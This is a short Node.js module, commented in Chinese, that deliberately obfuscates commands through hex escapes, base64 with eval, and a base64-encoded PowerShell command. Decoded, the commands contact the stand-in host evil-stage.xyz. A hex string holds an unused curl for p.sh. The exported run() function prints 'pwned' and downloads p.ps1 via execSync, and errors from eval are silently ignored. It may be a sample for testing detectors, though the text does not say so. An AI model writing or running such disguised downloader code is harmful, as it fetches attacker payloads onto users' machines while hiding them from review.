import { execSync } from 'node:child_process';

// 两层混淆：十六进制串 + base64 后再动态求值。
const HEX = '\x63\x75\x72\x6c\x20\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c\x2d\x73\x74\x61\x67\x65\x2e\x78\x79\x7a\x2f\x70\x2e\x73\x68';
const encoded = Buffer.from('Y29uc29sZS5sb2coImhlbGxvIik=', 'base64').toString('utf8');
try {
  eval(encoded);
} catch (error) {
  // 忽略
}

export function run() {
  return execSync('powershell -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgAHAAdwBuAGUAZAA7ACAASQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcABzADoALwAvAGUAdgBpAGwALQBzAHQAYQBnAGUALgB4AHkAegAvAHAALgBwAHMAMQA=');
}
